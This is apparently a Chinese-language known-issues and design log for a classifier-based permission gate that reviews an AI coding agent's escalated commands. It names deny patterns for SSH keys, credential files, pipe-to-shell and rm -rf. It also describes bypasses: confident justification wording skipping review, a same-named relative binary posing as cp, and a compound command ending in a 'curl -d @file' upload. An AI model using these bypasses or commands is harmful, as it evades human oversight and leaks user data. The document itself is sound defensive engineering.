   - 未纳入：语言层的删除 API（`python3 -c "shutil.rmtree(...)"`、Node `fs.rmSync`、`ruby -e File.delete` 这类**不出现在字符串位置**的调用）、`truncate -s 0 <file>`、重定向覆盖写（`> file`）、`mv <target> /dev/null`、`docker exec … rm`。解释器 `-c`/`-e` 载荷里**字面出现**的删除命令（`perl -e "unlink q(f)"`）已能命中；API 调用仍需语义分析，字符串匹配会大量误报。
   - 判据（防过度宣称）：对外只说「`rm` 类删除在闸门层被确定性拦下」，不说「一切不可逆删除都被拦」。

### B. `icon` 补丁（`patches/`，不影响审批行为）

3. **半原生宿主被静默判 `natively supported`（优先级 P2）**
   - **症状**：宿主若「有 `optionOf()` 透传、无 schema `icon` 字段」（用真实 0.2.1 前像字节构造 fixture 实测过），脚本报 `natively supported`、exit 0，**schema 永远不会被补**。
   - **影响被压低**：schemastery 的 `z.object` 不剥离未声明键（实测 `icon` 原样保留），所以 `optionOf` 仍拿得到 icon，丢的只是 schema 校验与类型。
   - **修法**：native 分支顺带核一次 schema 锚点；半原生时给一条明确提示，而不是干净地说「native」。
4. **`natively supported` 无活体目标 + 反向误归属（优先级 P3）**
   - 本机没有「宿主真自带透传」的安装，该分支只有合成 fixture + 「真机字节去 sidecar」覆盖。
   - 反向误归属：本方补丁 + 任何外来字节改动会让「sidecar 复现」失败 → 判 `natively supported`（**不写文件**，方向安全，但措辞会让人以为宿主自带）。暂不细分「无 sidecar」与「sidecar 复现不出」。
5. **归属判据是 UTF-8 文本比较，不是字节比较（轻微，可不修）**
   - `readFileSync(…, 'utf8')`。本仓产物均为 UTF-8，实践中等价；头注释已注明「compared as UTF-8 text」。要严格字节级需改成 Buffer 读写，动静大于收益。

### C. 测试债（轻微，已评估为不承重）

6. **`patch-icon.test.mjs` 的归属路径缺 count≥2 用例**：把 `applyEdits` 的 `countOf !== expect` 弱化为 `=== 0` 后 31/31 仍全绿（跨家族 review 变异实测）。**不修理由**：即便计数检查放行，后续还要求「重放结果逐字节等于当前文件」；两条路径误判的后果都只是 `already` / `native` 的**措辞**，两个分支都不写文件；写路径的 all-or-nothing 由 `missing` 循环独立承重（删掉该逻辑测试立刻红）。
7. **一条只断言日志措辞的用例**（`Host half: natively supported` / `Client half: still needs this patch`）：字节由相邻用例覆盖，单独看属措辞断言。

### D. 验证缺口（不是代码缺陷，但结论不能过誉）

8. **A3（deny 层真回合拦下）未做活体验证**：原验收提示要驱动自主提权 + `rm -rf`，被本插件分类器两次拒绝并触发熔断（拒绝是对的）。改为零副作用探针后**只做离线命中验证**（`mv /etc/<不存在路径>` 命中 deny 正则、`rm -rf /tmp/<不存在目录>` 命中删除守卫）。历史 0.1.7 轮次有活体记录。
9. **A4 未触达 allowPath 专路**：真回合里闸门 + 答复器 + 文件写出成立，但放行理由是 `one-token filter` 快路径，`curated allowPath` → `approval-bridge auto-allowed` 这条**专门通路本轮未被触达**；且同一次调用暴露了上面 A1 的重定向缺口。
10. **B 类三项**（熔断跳闸注入 / 另一条权限探测分支 / 非 auto-mode 不干预）仍按既有结构断言替代，本轮未触达。

### E. 既往条目（已修复，保留作回归背景）


- **★ `ask_user_question` 的答复在 `dsh ≥ 0.1.7-rc.2` 上不再进入分类器意图窗口 → 用户经由该工具给出的授权对闸门不可见**（2026-09-28 实测复现，**v0.16.1 已修复**；与 issue #3 同族：都是 session format v4 换形后插件仍在读 v3 信封）
  - **症状**：用户在 `ask_user_question` 里明确选了「确认执行」（答复原话记入会话），随后的提权 bash 仍被 `pre-execute-deny` 拒，理由为 **「The user only asked why OpenClaw is stuck; they did not authorize …」** —— 分类器看到的是**更早那条原始提问**，看不到刚发生的确认；连续两次同样被拒（改过措辞、改过命令，均拒）。
  - **根因（两条，互相独立，都在 `classifier.ts`）**：v4 宿主把工具结果从「OpenAI 信封」改成了**原生 tool 消息**，而意图窗口只认旧信封。
    | | v3（≤ 0.1.6，本机 2026-09-16 会话实测） | v4（≥ 0.1.7-rc.2，本机 2026-09-28 实测） |
    |---|---|---|
    | 工具结果 `message.role` | `'user'` | **`'tool'`** |
    | 内容块类型 | **`tool-result`**（`toolCallId` + 嵌套 `content`） | **纯 `text`** 块 |
    | 调用关联 | 块内 `toolCallId` | `message.source.callId` + 顶层 `toolCallId` |
    ① `renderUserIntent`（`classifier.ts:427-457`）在循环开头就有 `if (m.role !== 'user') continue`，**读完 role 就跳过了 `role:'tool'` 的消息** —— 后面那段专门处理 `srcKind === 'tool'` 的「答复算意图」分支在 v4 上**永远不会被执行**（死代码）。
    ② 即使跳过 role 检查，`hasAskUserAnswer`（`classifier.ts:325-333`）要求内容块 `b.type === 'tool-result'` 且 `toolNames.get(b.toolCallId)` 命中；v4 的工具结果**没有任何 `tool-result` 块**（本机全会话普查：`{text:82, reasoning:42, tool-call:72}`，`tool-result` = **0**），且 callId 搬到了 `source.callId` / 顶层字段 → 判定恒为 false。
  - **后果**：① 工具中介的授权通道**整条失效**（fail-closed 方向，不误放，但用户「我确认了」在闸门侧不存在）；② `intentHash`（M-34 缓存键成分）在答复后**不变** → 陈旧 DENY 可吞掉新鲜的工具授权；③ 直接人话（`role:'user'` + `source.kind==='user'`）不受影响 —— 所以表现为「用户直接在对话里说就管用，勾选项不管用」，极易被误读成模型不听话。
  - **实测证据**（session-38670fd9，2026-09-28 00:08 HKT）：`seq 217/218` 记录 `ask_user_question` 调用与答复（`{"answers":[{"id":"confirm_cmds","selected":["确认，按这四条执行"]}]}`）落在 **00:08:50**；**8 秒后**（00:08:58）的提权 bash 仍被拒，`decisions.jsonl` 的 reason 明说「用户只问了为什么」。答复消息形态：`role:'tool'`、`source:{kind:'tool',callId}`、`content:[{type:'text',text:'{"answers":…}'}]`。
  - **修复方向**：意图窗口**同时认两种形态**——(a) `role:'tool'`（或保留的旧 `role:'user'`+`kind:'tool'`）且 callId 对应工具名为 `ask_user_question` 的消息；(b) 答复载荷从 `tool-result` 块**或** text 块（JSON 字符串）里取。**不变的硬约束**：只有 callId 映射到 `ask_user_question` 的结果才算授权 —— 普通工具输出、插件注入、模型消息依旧**永远不能**授权（v0.15.1 的立场），否则等于把工具输出变成提权通道。
  - **回归测试要求**：两种信封各一份**真实抓取的 fixture**（v3 形态 / v4 形态），断言两者的 `renderUserIntent` 输出都含答复行、且 `intentHash` 随答复变化；再加一份「普通工具输出（非 ask 工具）」的反向断言，防止放宽成「任何 tool 消息都算授权」。测试须同时覆盖 `src/` 与 `lib/`（防源码改了产物没重建）。
  - **修复实现（v0.16.1，`src/classifier.ts`）**：意图窗口改为**信封无关**的两条通道，其余语义一字不动。
    1. **直接人话**（通道一）：`role:'user'` 且 `source.kind === 'user'`，或 `source` 整个缺失（老宿主兜底）——**与修复前完全一致**。
    2. **工具型授权**（通道二）：消息是 **tool-result 载体**（`role:'tool'`，**或** `source.kind === 'tool'`，**或**内容含 `tool-result` 块）**且**其 callId 反查工具名为 `ask_user_question` **且**不是错误结果。
    3. **callId 三处按序取**：`message.source.callId` → 顶层 `message.toolCallId` → `tool-result` 块的 `toolCallId`；**答复载荷**取自 `tool-result` 块的嵌套 `content`（v3）**或** text 块（其文本是答案 JSON，v4）；**错误标记**同样两种：块级 `isError`（v3，块存在时以块级为准）/ 消息级 `isError`（v4）。
    4. **role 比较经 `as string` 放宽**：本仓 devDependency 的 `dsh-llm`（`0.1.0-rc.8`）的 `Message` 联合里**还没有 `'tool'`**（`'system' | 'user' | 'assistant'`），类型面不能假定宿主已升级；运行期按真实值比较，等价于既有的「namespace-import + 运行时探测」兼容立场。
    5. **硬约束不变**：**只有 callId 映射到 `ask_user_question` 才算授权** —— 普通工具输出、插件注入、模型消息依旧**永远不能**授权（v0.15.1 的立场），否则等于把工具输出变成提权通道。
    6. **顺带加固**：意图窗口对 `content` 不是数组的消息**跳过**而不是抛错（v4 的 role 联合新增了 `'tool'` / `'developer'`，本函数要读**每一条**宿主消息；抛错会以插件错误的形式打断每一次受闸门管辖的调用）。
  - **回归测试实现（v0.16.1，`scripts/smoke.test.mjs` + `scripts/fixtures/intent-envelopes.json`）**：**两种信封各一对真实抓取**（ask 正例 + 非 ask 反例），落码时由脚本直接从真实会话日志导出，**只把本机绝对路径替换为 `/Users/x`**，其余逐字：
    - **v4 形态**：本机真实 v4 会话日志（**就是暴露本 bug 的那次**）—— assistant `tool-call` 块（seq 216）+ `tool/result` 消息（seq 218：`role:'tool'`、`source:{kind:'tool',callId}`、顶层 `toolCallId`、text 块载荷、消息级 `isError`）；反例 = assistant seq 276 + `tool/result` seq 278（`bash` 工具）。
    - **v3 形态**：本机真实 v3 会话日志（session `2640f4ef…`）—— assistant `tool-call` 块（seq 158）+ `tool/result`（seq 161：`role:'user'`、`source.kind:'tool'`、`tool-result` 块携带 `toolCallId` + 嵌套 `content` + 块级 `isError`，**与宿主 v3→v4 迁移 `liftToolResult()` 的前置断言完全一致**）；反例 = assistant（`bash`）+ wrapper seq 80。
    - 断言：两种信封的 `renderUserIntent` 都产出 `user:` 行、含答复原文**与所答问题**；`hashString(renderUserIntent(…))` 在答复前后**不同**（M-34 缓存键）；**反向断言** —— 非 ask 工具的 tool 消息（两种信封各一）都**不得**进入意图窗口；**取消/失败断言** —— 把真实答复的 `isError` 置真（v3 块级 / v4 消息级）后必须回到空窗口；**src + lib 结构断言**（两个实现文件都含 `isToolResultCarrier` / `toolResultCallId` / 新分支，且都不再含旧的 `if (m.role !== 'user') continue`）——防「源码改了产物没重建」。
    - **取证工具陷阱（本轮实际踩到，记录以免重犯）**：**`zstdgrep` 在本机这些多帧 `.zstd` 会话日志上静默返回 0 命中**（同文件用 `zstdgrep -c 'tool-result'` 得 0、用 `zstd -dc | grep -c` 得 594）。第一轮 v3 普查因此误判「本机无任何 v3 的 ask 答复」，差点把 fixture 降级成「真实信封 × 拼接载荷」；改用 `zstd -dc | grep`（或先解压再解析 JSON）后找到了**真实完整**的 v3 ask 答复。**结论：在这种日志上做存在性判断前，必须先用已知内容做一次阳性对照**。
  - **离线红绿对照（v0.16.1 证据）**：同一对 fixture 跑修复前的 `lib/classifier.js`（`git show HEAD:lib/classifier.js`）—— **v4 = 空窗口（红，bug 复现）**，v3 = 正常渲染（说明回归只发生在 v4 信封上）；跑本版 —— **两者都渲染出答复行（绿）**。

- **分类器路由解析**：`resolveRoute` 优先级为 `config.classifier → session request header → agent.options`；`classifier.provider/model` 为空时，分类器跟随会话**实际模型**（当前为 DeepSeek），而不是 agent 默认模型。若会话模型本身重/不稳定（reasoning 高开销）导致频繁 `classifier returned no verdict`，建议**固定专用分类器路由**（`classifier.provider/model` 指向支持 `reasoningEffort: off/low` 的轻量非 reasoning 模型）。
  - **2026-11-04 部署决策（本机 web / desktop 两个 profile）**：`classifier.provider` 与 `classifier.model` **均置空**——每个 session 的分类器用该会话**当时在跑的模型**，会话中途切模型时分类器自动跟着切，不再固定路由。动因：固定路由把可用性押在单一 provider 上，该路由一旦撞配额（实测 429），分类器连续 `classifier-fail`，`failClosed` 把灰区一律判拒绝，且该故障与「动作是否危险」无关。边界：会话模型所属路由若拒绝 `reasoningEffort`，插件去掉 effort 重试一次，仍无裁决则 fail-closed 拒绝该次操作（此时换该会话的模型即可，不必改配置）。配置层改动需重载插件树（重启 DSH 或用重启按钮）才生效。
  - **验证（2026-11-04，本机在跑实例）**：离线以真实 `lib/classifier.js` 的 `resolveRoute` 跑 5 条断言全通过（空配置 + 会话 A 头 → A、+ 会话 B 头 → B、无头 → agent 选项、固定配置覆盖会话头、只固定 provider 时 model 跟随）。活体两次真实裁决：15:54:40 一次工作区外写操作 → 允许（带分类器理由），15:55:13 一次删除 + 读审计日志的合成命令 → 拒绝（同样带理由）；两次**均无** `classifier-fail`，说明解析出的路由可正常返回裁决（旧固定路由此时是 429）。**已知可观测性缺口**：成功裁决不落 `route` 字段，只有 `classifier-fail` 才记路由，因此「某次成功裁决具体走的哪个 provider/model」无法从审计日志直接读回——需要时按 `classifier-fail` 出现与否判断路由是否可用，而不是逐条确认路由串。

- **`lib/types/config.d.ts` 存在与本机工具链相关的类型生成漂移**（2026-09-28 独立 review 检出；低优先级，**不影响运行**）：本地 `tsc` + 已装 `schemastery 3.18.4` 重新生成时，`Config` 的 `.d.ts` 会多出 `NoInfer<…>` 包裹与三参 `z<…, "defined">` 泛型（约 158 行纯类型签名变化），而入库版本是早先工具链产物。当前**刻意不回填**（v0.16.1 是 PATCH，保持 diff 聚焦；这层只影响 TS 类型面）。处置方案二选一，留待专门一次 chore：① 在固定工具链版本下重新生成并单独提交；② 把 `lib/types/` 从公开类型面移除（`exports.types` 只指 `lib/types/index.d.ts`）。**注意**：任何一次 `npm run build` 都会重新生成该文件，提交前需有意决定是否带上。

- **裁决缓存签名两侧不一致 → 审批路径二次分类，且第二次看不到命令原文**（2026-09-11 实测复现，影响 v0.12.0；**v0.13.0 已修复**，见变更历史）
  - **症状**：同一动作在 pre-execute 门被判 allow（`decisions.jsonl` 写 `pre-execute-allow`），约 2 秒后 approval 路径却写 `decision outcome:rejected`，命令最终未执行。日志呈现「先放行、后否决」的矛盾对。
  - **根因**：`VerdictCache.sig(toolName, reason, args, maxChars, intentHash)`（`cache.ts:36-42`）以 `args.command || reason` 作为签名主体，但两侧传入的 `args` 不同：

    | 调用点 | 传入 args | 签名主体 |
    |---|---|---|
    | `pre-execute.ts:306` | `exec.arguments` | **命令原文** |
    | `index.ts:169` | `undefined`（`index.ts:118`：approval path doesn't carry raw args） | **escalation reason 文本** |

    两个 key 恒不相等 → 缓存 100% miss → approval 路径必然重新调用分类器。
  - **放大器**：approval 路径的分类器输入 `promptInputOf({toolName, reason, userIntent})`（`index.ts:213`）**不含命令原文**；分类器只能凭 justification 散文 + 会话文本判断，于是从旧上下文里挑理由（实测产出「read_image 仍被硬阻断」「用户说过先别动」等已过时论断）并给出 reject。**信息更少的那次裁决反而覆盖信息更全的那次**，与决策链 ④「裁决缓存命中 → 复用」的设计意图相悖。
  - **实测记录**（2026-09-11，session-b90da777，命令为 `~/bin/trash ~/.agents/skills/see-image`）：

    ```
    04:20:04  pre-execute-allow  "Deleting the user-explicitly-named obsolete see-image skill…"
    04:20:06  decision  outcome=rejected
    04:21:43  pre-execute-allow  "User explicitly authorized deleting these two named skill…"
    04:21:45  decision  outcome=rejected
    ```
  - **修复方向**：`decideAuto` 改用 `callId` 作缓存 key（approval 桥接本已按 callId 记录），或在 approval 请求 payload 中透传原始 args；退一步也应让 approval 路径的分类器拿到命令原文。
  - **修复落地（v0.13.0）**：`decideAuto` 按 `req.callId` 从 `deriveMessages()` 恢复精确的 tool-call 块（`restoreToolCallArgs`，`classifier.ts`）取回 `arguments`，作为 `VerdictCache.sig` 的 args → 与 pre-execute 侧同签名、同调用命中 `ALLOW`/`DENY` 缓存；恢复的 command 原文同时传入 `promptInputOf`（`PromptInput.command`）供 approval 分类器判断，deny 频带检查也改用恢复的 args。恢复失败（callId 在窗口外）回退原 reason 签名，不劣于现状。
  - **临时绕法**：白名单内路径优先用 `write`/`edit` 文件工具（走 approval 桥接，零评审零分类器），不要用 bash 写命令。

- **bash 写命令目标提取对「包装脚本 + `~` 路径」返回空 → allowPath 与桥接对 bash 整体失效**（2026-09-11 实测复现；**v0.13.0 已修复**，见变更历史）
  - **症状**：`pre-execute-bashop` 事件恒为 `bashDests=[]`，即使命令明确写了 `~/bin/trash ~/.agents/skills/see-image`。
  - **后果**：allowPath 分支要求 `allowPathTargets.length > 0`（`pre-execute.ts:284`），因此 (a) 已在 `config.allowPaths` 中的 `~/.agents` **完全不参与判定**；(b) `bridge.record(exec.callId, …)`（`pre-execute.ts:295`）不执行 → approval 路径的确定性放行通道（`index.ts:137-149`）永不命中 → 只能落到上一条的二次分类，结果取决于两次分类是否一致。同日另一次会话安装 pptx skill 同为 `bashDests=[]`，但两次分类恰好都 allow → `allowed-once`，即**同类命令的成败取决于分类器抛硬币**。
  - **修复方向**：`bashWriteDestinations` 增加 `~` / `$HOME` 展开，并识别「包装脚本 + 路径参数」形态；至少在命令中出现绝对/home 路径时不应返回空集。
  - **修复落地（v0.13.0）**：`collectSegmentDestinations` 对全部参数 token 统一叠加 `expandHome`（`~` 展开）；`trash` 从良性工具表移入写命令表，`destinationsOf('trash')` 返回全部位置参数（**被删目标**）——trash 是可恢复删除（回收站），目标须全部在 `allowPaths` 内才信任。**否决**「未识别命令 + 出现绝对路径即提取」的通用放宽：脚本内部可 `curl | sh` 下载执行，提取其参数会击穿 allowPath 信任边界；仅识别语义确定的可恢复删除包装脚本。

- **★ 闸门的覆盖面由「是否需要提权」决定，而不是由「动作风险」决定**（2026-09-12 由 `decisions.jsonl` 实证，**未修复，已知取舍**）
  - **事实**：`decisions.jsonl` 里 **228 条 `pre-execute-bashop` 全部 `esc=true`** ——
    **门只在命令申请沙箱提权时才审查**。
  - **因此**：同一个 `npm publish` / `git push --tags`，在**会话工作区内**跑由沙箱直接放行、
    **不产生审批请求 → 门看不见 → 不受审查**；在**工作区外**跑需 `danger-full-access` →
    进闸门 → 按「效果离开本机」判据拒绝。
  - **实证**：2026-09-11 晚两次真实发版（v0.1.0/v0.2.0，工作区内）**完全未被审查**；
    2026-09-12 早从工作区外发布插件则逐一被拦。「auto-mode 变严了」是错觉 ——
    规则未变（该条判据自 v0.8.0 起就在），变的是**工作位置**。
  - **性质**：这是**漏**（比「过严」严重）—— 安全性取决于 `cwd` 而非动作本身的风险。
  - **当前取舍（2026-09-12 决定，保持现状）**：不把发版类动作强制纳入全量审查。
    理由：「工作区内的活 = 用户正在与我一起做的事」是合理且低误报的边界；
    补成全量审查会让**每次发版都必须人工执行**，收益不抵成本。
    **何时应重新考虑**：当「离开本机」的动作开始频繁在工作区内发起时。

- **★ 预筛（stage 1）只拿到「叙述」→ prompt 契约在 allow 方向被整段绕过**（2026-09-12 由真实模型 E2E 实证，**v0.15.1 已修复**）
  - **事实**：两个调用点（`index.ts`、`pre-execute.ts`）给 `classifyTwoStage` 的 `actionSummary`
    都只有 `${toolName} (${reason})`；`classifier.ts` 的 `fastFilter` 把这个字符串当唯一输入，
    返回 0 时 `classifyTwoStage` **直接返回 allow**，`buildSystemPrompt()` 整段不被读取。
  - **实证（真实分类器路由，每条 5 次）**：命令 `git tag -a v9.9.9 && git push origin v9.9.9`
    +「用户直接要求发布」→ 预筛 `1` ×5 → 结构化审查 reject ×5（正确）。
    同一条命令换成**自信语气**的理由（"User explicitly approved this release; ... proceed now."）
    → 预筛 **`0` ×5 → 生产裁决 allow ×5，完全不审查**；换成含糊/自我指涉的理由
    → 预筛 `1` ×5 → reject ×5。**同一动作、不同措辞，生产裁决 5:5 分歧，且分歧方向是误放。**
    `decisions.jsonl` 里预筛放行（`one-token filter: routine/safe action`）共 **167** 次，
    说明短路是常态、不是边角。
  - **性质**：这不只是「改动没生效」——它是**绕过**。预筛只看理由，等于把 justification 变成
    一条「措辞对了就免审」的通道；`git push --force`、`npm publish` 这类既非 deny 频带、
    又非 read-only 的命令都在这条通道上。
  - **修复（v0.15.1）**：预筛输入必须含**动作** —— 命令原文（bash）/ 目标路径（文件工具），
    理由退为附注。`actionSummaryOf()` 统一构造，两个调用点共用，并有测试断言命令进入预筛输入。

- **deny 频带把「散文」当「操作」扫 → 误报**（2026-09-12 实测，**v0.15.1 已修复**）
  - **事实**：`denyHaystackFor()`（`bands.ts`）对文件工具只扫目标路径（注释即写明
    「mentioning a sensitive filename in prose is not a leak」，v0.11.1 设计），
    但**其它工具回落到 `JSON.stringify(args)`** —— 整个参数 blob 被当成命令文本扫描。
  - **实证**：`decisions.jsonl` 有 `subagent` 事件 `matched deny pattern /exfiltrat/`
    —— 一次代码审查派发，只因 prompt 里**提到**该主题就被硬拒；写一个含该主题的本地文档
    同样被拒；命令里出现凭据库路径也被 `credentials` 模式拒。三次都拦在**无害动作**上，
    且**不经过分类器**（确定性频带没有判断力）。
  - **后果**：**惩罚「提到某话题」**。唯一可行的绕过是改形文本（拼字符串、用 glob），
    于是确定性层——唯一不看措辞的一层——被训练成可规避，审计日志留下的也是改形文本。
  - **修复（v0.15.1）**：① 频带只匹配**操作**：bash 扫命令原文、文件工具扫目标路径、
    **散文承载型工具（无命令、非文件工具）不再把参数散文当操作扫**；
    ② 词形模式收窄：删 `exfiltrat`（纯散文词，从不是操作）、把内联/泛化的密钥词模式收窄为
    **内联密钥材料**（`-----BEGIN … PRIVATE KEY-----`）、`credentials` 收窄为**凭据库文件名**；
    ③ 结构型危险模式（`.ssh/`、`id_rsa`、`authorized_keys`、`.pem`、`.env`、管道执行、
    系统路径移动、docker 卷删除）**仍硬拒**；
    ④ 散文文本只应用「操作形」内置模式，词形内置模式不参与。
  - **残留风险（明示）**：散文里描述的危险动作不再被频带拦（例如派发一个 prompt 里写着
    读取密钥的 subagent）。缓解：该 subagent **真正执行**时那一步是 bash 调用，命令原文仍被频带扫；
    文件写入仍扫目标路径。即防线从「散文」下移到「真实操作」，这是刻意取舍：
    散文误报的训练成本高于它拦下的重复覆盖。
  - **实现补充（v0.15.1b，in-session 实测暴露）**：频带有**两个执行点** —— `classifyBand`，
    以及 pre-execute 门里**自建**的扫描（`denyHaystackFor` + `matchRule`）。第一版修复只改了
    `classifyBand`，门那条路仍用全量模式扫散文 → 重启后在真实会话中**误报复现**
    （散文承载型工具提到密钥路径仍被硬拒）。现收敛为单一 `scanDenyBand()`
    （haystack + 散文作用域 + 匹配一起收进同一函数），两处共用，并加**结构守卫测试**
    （`pre-execute.ts` 不得再出现 `matchRule` / `denyHaystackFor`）。教训：
    **「共用」必须连作用域一起共** —— v0.14.4 只共用了 haystack，作用域这次就从缺口漏了出来。
  - **★ 词形模式收窄被整条回退（v0.15.1，独立 review 检出、逐条复现）**：v0.15.1 把
    `(?<![a-zA-Z0-9])credentials\b` 收窄为「凭据库文件名」，理由是消除误报。**实测证明这是错的修法**：
    收窄后 `cat ~/.git-credentials`（git 凭据助手明文库）、`cat ~/.config/gcloud/credentials`、
    `cat credentials` **全部不再命中**，而旧模式三者都能命中 —— 静默丢掉真实覆盖。
    更严重的是：**非提权的 bash 调用永远不进分类器**（`pre-execute.ts` 只在
    `isEscalation || isOutOfTreeFileOp` 时分类），所以这一类没有任何兜底。
    教训：**散文误报应由散文作用域解决，不应靠收窄模式** —— 后者对散文没有额外收益
    （散文已被 `SUBJECT_ONLY` 跳过），却会削掉操作文本上的真实覆盖。已回退为原模式 + 加入
    `SUBJECT_ONLY_DENY_SOURCES`（散文仍跳过，bash 覆盖恢复）。
    **代价明示**：bash 命令文本里（含 heredoc 写文档）提到该词会再次被硬拒 —— 属可接受代价。

- **散文承载型工具的提权裁决只看得到叙述**（v0.15.1 遗留，**v0.15.1 修复**；独立 review 检出）
  - 现象：`actionSummaryOf` 只接受 command/paths，两者都没有时摘要退化为
    `subagent\njustification: …`；`buildUserMessage` 也只渲染 `tool:`/`command:`/`target paths:`/`reason:`，
    **完全没有参数**。于是「派发一个 prompt 里写着读密钥的 subagent 并请求提权」这类调用，
    预筛与结构化审查**都只看到 agent 的 justification** —— 正是 v0.15.1 要修的那个病，在非 bash/
    非文件工具上原样保留（而散文作用域又刚把频带对这类 prompt 的拦截去掉了）。
  - 修复：`PromptInput.argsPreview`（截断预览），非 command/非文件工具在**提权请求**时把参数预览
    同时喂给 `buildUserMessage` 与 `actionSummaryOf`。

- **预筛的 0/1 解析是「首匹配」，命令里的数字会污染裁决**（v0.15.1 修复；review 检出）
  - 背景：v0.15.1 把**命令原文**放进了预筛输入，于是命令里的数字（`v0.15.1`、`http://x/0`、`exit 0`）
    会被聊天式回复「复述」出来，而 `/(^|\D)([01])(\D|$)/` 取**第一个**匹配 → 把真正的 `1` 读成 `0`
    → **跳过结构化审查**（正好是 allow 方向）。
  - 修复：先接受恰好为 `0`/`1` 的回复；否则统计全部独立数字，**唯一**才采信，出现多个/冲突 → 返回
    null（走完整审查，fail-closed）并记日志。

- **结构性守卫太弱**（v0.15.1 加固；review 检出）：原先只对两个 `src/*.ts` 做「标识符缺席」断言，
  新文件 / 改名助手 / 内联 `patterns.find(p => p.test(...))` 都能绕过。现改为遍历全部 `src/*.ts`
  **与 `lib/*.js`**（真正运行的产物）断言 `matchRule(`/`denyHaystackFor(` 只出现在 bands 内。

- **授权来源的边界：已核实并收窄一格**（2026-09-12 review m7 检出 → 同日实测后加固）
  - 原条件 `srcKind === undefined || srcKind === 'user'` 会把「**有 `source` 对象但没有 `kind`**」
    的消息也当成用户直说。在「用户意图是唯一授权来源」的契约下，这等于给「来源不明」的注入
    留了一道签字门。
  - **实测（本机真实会话日志，491 条 `user` 角色消息）**：`tool` 489、`user`（人类）、
    `plugin`、`agent-instructions`、`agent-message`、`subagent-settled` —— **无一条缺标签**。
    即所有非人类注入都带 `kind`，兜底分支在本机不可达。
  - **加固**：只有「**完全没有 `source` 对象**」才走兼容回退（旧宿主可能不打标签；删掉它会让真实
    用户消息在老宿主上完全无法授权）；「有 `source` 却没有 `kind`」**不再采信**。
    有测试覆盖五种来源形态。
  - 工具型授权通道（`ask_user_question` 的答案）本来就是严格的（按 `toolCallId` 反查工具名）。

- **prompt 契约测试是子串断言，锁不住语义**（2026-09-12 review，**v0.15.1 部分加固**）
  - 4 条 `sys.includes(...)` 测试只能证明「该句子还在」，不能证明：句子只出现一次（两处
    `LEAVE THIS MACHINE` 删一处仍绿）、语义未被尾部从句反转、旧粗词未被换个拼法写回。
  - v0.15.1 起改为：负向断言用正则（`/(?:shared[^\n]{0,5}production[^\n]{0,5}external)/`）而非字面串，
    并新增**行为型**断言（预筛输入必须含命令原文）——行为断言才是能真正锁住 S1 的那类。

- **已登记待评估的既有取舍**（2026-09-12 review 轻12；**v0.15.3 回填**——此前只写在 v0.14.4 的历史条目里、本节缺失，属「spec 虚记」）：
  - **gate 不执行 deletionGuard**（**v0.18.0 已修复**，见「变更历史」；本条保留作回归背景）：`deletionGuard` 档在 `classifyBand`（`bands.ts`：永久删除 → 提示改用 `trash`），而 pre-execute 门走 `scanDenyBand`（v0.15.1 收敛后的单一扫描），不跑 `matchDeletion` → 该档实际上只对 approval 路径生效；非提权 bash 调用本就不进分类器（见上一条覆盖面取舍），所以这一类无兜底。**修复时补充核实的三个新事实**（issue #4 之前未登记）：① 唯一调用点传的是 `` `${reason}\n${commandText}` ``，而 `DELETION_RE` 的 `^` 无 `m` 标志、字符类又不含 `\n` ⇒ 除了命令串本身带 `;&|` 的情形，该档在 approval 路径**也必然 miss**，等于死代码；② 传 `reason` 还违反本仓「只扫操作、不扫散文」的硬约束（模型解释里提一句 `rm -rf` 就会误拒）；③ 普通 bash 透传不写任何审计记录 ⇒ 不可逆删除可以**零留痕**。
  - **approval 桥接按裸 `callId` 索引、无会话隔离**：`bridge.record(callId, …)` / `take(callId, toolName)` 不带 sessionId——跨会话同名 callId 理论可命中（TTL 60s + 消费即删 + toolName 校验使其实际很难发生，但隔离性弱于其它缓存）。
  - **`ls*` 等宽 glob**：`DEFAULT_ALLOW` 的 `ls*` 会匹配 `lsof`、`lsblk` 等非列表命令（前缀 glob 语义即如此）。
  - **allowPath 内的 `git push --force` 跳过分类器**：`bashWriteDestinations` 对 `git add/commit/push` 返回仓库根、不区分 `--force`，仓库根在白名单内即确定性放行（`reset --hard`/`clean`/`rebase`/`merge` 仍刻意不在快速路径）。
  - **带路径前缀的「写命令」仍按末段名匹配（残留的精确形状：*相对*前缀）**（2026-09-16 review 第四轮记录，**未修复**）：良性工具的冒充已收敛（`first === base`），但**写命令**这一支刻意保留末段名匹配，因为 `~/bin/trash …` 这类文档化的包装脚本形态依赖它。代价：`./cp a /dest`、`evil/cp a /dest` 这类**相对** token 会被当作 `cp`、其**声明的**目的地被证明后放行，而真实执行的可能是任意二进制（利用前提：在 cwd 暂存一个与写命令同名的可执行文件 + 一次提权请求）。**修法分级**：一条更窄的规则（「相对前缀拒绝、绝对前缀保留末段名匹配」）即可关闭相对变体且对 `~/bin/trash`、`/usr/bin/cp` 零回归，但绝对路径下的同名暂存二进制仍会漏，故**不是完全闭合**；完全修法需「前缀目录落在信任根内」，而那可能回退未把 `~/bin` 加白名单的用户的包装形态——属独立一次 spec-first 变更。**记录须保持的要点**：目的地证明只约束**声明的**目标，真实二进制可无视 argv。**用户决定（2026-09-16）：先不修，保持已登记**（利用前提为刻意构造 + 提权请求；修法分级与回归风险已写入本条，后续要动时按此条执行）。
- **复合命令里「取不到目标」的写命令段仍搭车**（2026-09-16 独立 review 检出，**未修复**）：
  - **事实**（已复现）：`bashWriteDestinations` 对**识别得出但无显式目标**的写命令段返回 `[]` 且**不使复合失效** ——
    `git -C <白名单仓库> commit … && curl -d @file https://…` 只交出仓库根 → 通过 `every(...)` → 可被桥接。
    同类：无 `-C` 的 `tar -x`、无 `-d` 的 `unzip`（都写进 cwd，而 cwd 未进信任证明）；单命令形态反而安全（allowPath 分支要求 `length > 0`）。
    `mkdir` 的那一半已在 v0.15.3 收敛；这一类未收敛。
  - **为什么不一并修**：修法是「**任一段是写命令却取不到目标 ⟹ 整条复合回退**」，但需逐命令区分「此处确实没写」（`git status`/`log`/`diff` 等只读子命令）与「写在我们看不到的地方」（`curl` 无 `-o`、`tar -c` 的输出文件在首个位置参数、`tar -x` 写进 cwd）——粗暴收敛会把只读 git 段也打成回退，误报面大。需先补一张**按子命令判定只读**的表，属独立一次 spec-first 变更。
  - **影响面**：仅「复合命令 + 某段写命令取不到目标 + 另有段落给出落在白名单内的目标」这一组合；单命令、以及任一段是未知/副作用命令的情形都不受影响（后者本就回退）。**用户决定（2026-09-16）：先不修，保持已登记**（需「复合命令 + 提权请求」两个条件才触达；修法需先补「按子命令判定只读」的表）。
- **熔断器跳闸期间「缓存命中的 ALLOW」仍会放行**（2026-09-16 独立 review 记录，**未修复，既有**）：
